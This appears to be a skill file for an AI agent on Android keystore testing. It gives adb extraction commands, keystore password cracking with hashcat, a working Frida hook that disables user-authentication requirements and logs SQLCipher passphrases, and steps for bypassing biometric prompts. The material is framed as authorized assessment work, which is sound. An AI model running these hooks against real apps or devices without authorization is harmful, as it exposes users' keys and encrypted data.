---
name: android-keystore-abuse
description: Android keystore extraction, attestation gaps, encrypted storage and biometric bypass. v0.1.0
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, android]
tags: [android, keystore, cryptography, frida, mobile, apk, bks, sqlcipher, biometric]
related_skills: [mobile-reversing, mobile-app-api, bug-bounty-reporting]
---

# Android Keystore Abuse

## When to Use
Use when a mobile assessment touches key material: keystore files bundled in APKs or pulled from app data, BKS/JKS/PKCS12 parsing, Android Keystore (software/TEE/StrongBox) claims, SQLCipher or EncryptedSharedPreferences secrets, biometric CryptoObject gates, or key-rotation logic. Load alongside `mobile-reversing` for APK teardown and `password-attacks` for cracking the extracted keystores.

## Procedure

1. **Locate key material.**
   Unpack the APK and enumerate app data on a rooted device/emulator:
   ```bash
   apktool d target.apk -d apk_out
   find apk_out -iname "*.bks" -o -iname "*.jks" -o -iname "*.p12" -o -iname "*.keystore"
   adb root && adb shell "su -c 'ls /data/data/<pkg>/files /data/data/<pkg>/shared_prefs'"
   adb pull /data/data/<pkg>/ .
   ```
   *Check:* at least one candidate keystore file or `shared_prefs` XML containing Base64 key blobs is on disk.

2. **Parse keystores and attack the password.**
   BKS/JKS are legacy containers; passwords are frequently hardcoded or low-entropy.
   ```bash
   keytool -list -keystore store.bks -storetype BKS   # provider: bcprov
   # or programmatically: KeyStore.getInstance("BKS", "BC")
   hashcat -m 22000 bks.hash wordlist.txt            # if converted to hash format
   strings -a classes.dex | grep -iE "password|keystore|storepass|secret"
   ```
   *Check:* store opened (or password cracked) and `keytool -list` prints alias + algorithm.

3. **Classify Android Keystore strength (attestation gaps).**
   Software-backed Keystore keys are only protected by app-layer code — extractable with root/Frida. TEE/StrongBox keys are hardware-bound, but devs routinely fall back to software silently.
   ```bash
   adb shell cmd keystore list
   # Runtime probe via Frida:
   frida -U -f <pkg> -l keystore_probe.js   # hook KeyPairGeneratorSpec / KeyGenParameterSpec
   ```
   In the hook, log `isInsideSecureHardware()`, `getSecurityLevel()`, and whether `setUserAuthenticationRequired(true)` is set. Key attestation chain (`KeyChain.verify` / Google root) tells software vs StrongBox; a missing or self-signed attestation chain means the "hardware-backed" claim is unverified.
   *Check:* recorded verdict per key: SOFTWARE (extractable), TEE, or STRONGBOX, with the attestation chain saved.

4. **Dump keys from encrypted storage at runtime.**
   SQLCipher passphrases and EncryptedSharedPreferences master keys almost always transit through Java crypto APIs — hook them instead of reversing obfuscated strings:
   ```js
   // frida hook (keystore_dump.js excerpt)
   Java.perform(function () {
     var sp = Java.use("android.security.keystore.KeyGenParameterSpec$Builder");
     sp.setUserAuthenticationRequired.overload('boolean').implementation = function (b) {
       console.log("[!] setUserAuthenticationRequired(" + b + ") -> forcing false");
       return this.setUserAuthenticationRequired(false);
     };
     var db = Java.use("net.sqlcipher.database.SQLiteDatabase");
     db.openOrCreateDatabase.overload('java.lang.String','java.lang.String','net.sqlcipher.database.SQLiteDatabase$CursorFactory').implementation = function (p, pass, f) {
       console.log("[+] SQLCipher pass: " + pass);
       return this.openOrCreateDatabase(p, pass, f);
     };
   });
   ```
   Run it, drive the app (open the DB / trigger login), collect the plaintext keys from the Frida console.
   *Check:* plaintext SQLCipher passphrase or Android Keystore alias + raw key bytes captured.

5. **Bypass biometric CryptoObject gates.**
   Two paths: (a) if the app calls `BiometricPrompt` but stores/uses the key outside the crypto callback, hook `authenticate()` to invoke the success callback without authenticating; (b) if the key was generated with `setUserAuthenticationRequired(false)` or with an auth-per-use that falls back on `KeyPermanentlyInvalidatedException`, hook the fallback branch to keep using the key. Validate which path exists from step 3's spec log before choosing.
   *Check:* protected data (keystore-decrypted payload or gated screen) obtained while biometric was never satisfied.

6. **Test key rotation and revocation.**
   Check whether rotation actually invalidates old material: capture an old key/session token from step 4, trigger rotation (app update, `rotate()` call, time-based rollover), then replay with the old key. Failure to reject stale keys is a finding.
   *Check:* old key accepted or rejected after rotation, recorded with timestamps.

## Pitfalls
- BKS needs the BouncyCastle provider registered explicitly; modern JDKs silently return the wrong provider and throw confusing `IOException`.
- EncryptedSharedPreferences master key may itself live in software Keystore — the TEE verdict on the master key decides whether the whole chain is extractable.
- Attacked app versions differ from the deployed build: re-verify the APK hash matches the production package before reporting.
- Frida hooks fail on apps with anti-frida checks; use gadget repackaging (`objection patchapk`) or spawn-time hooking, and re-check after the app's integrity check fires.
- `isInsideSecureHardware()` lies for some OEM KeyMint implementations; prefer attestation chain verification over the flag alone.

## Verification (MANDATORY)
- **Fresh reproduce:** wipe app data (`adb shell pm clear <pkg>`), redo the winning path end-to-end on a clean device/emulator, save raw Frida console + `adb logcat` output. No cached artifacts from the discovery run.
- **Negative control:** run the same hook/probe against an app known to use StrongBox/TEE keys (or a key confirmed hardware-bound) and show the extraction does NOT yield plaintext — proving the finding is real, not a hook artifact.
- **60s artifact check:** within 60 seconds, produce: (1) raw capture file, (2) decrypted payload (e.g. opened SQLCipher DB row or decrypted blob), (3) one-line reproduction command.
- Verdict: **CONFIRMED** if fresh reproduce + negative control + artifacts all hold; otherwise **REJECTED** — delete every rejected finding and its artifacts.

## Handoff
- `mobile-reversing` — APK teardown, dex deobfuscation, native lib analysis before this skill.
- `mobile-app-api` — replay extracted keys/tokens against the backend API surface.
- `password-attacks` — cracking keystore passwords and key derivation at scale.
- `bug-bounty-reporting` — write up confirmed findings with the fresh-reproduce evidence bundle.
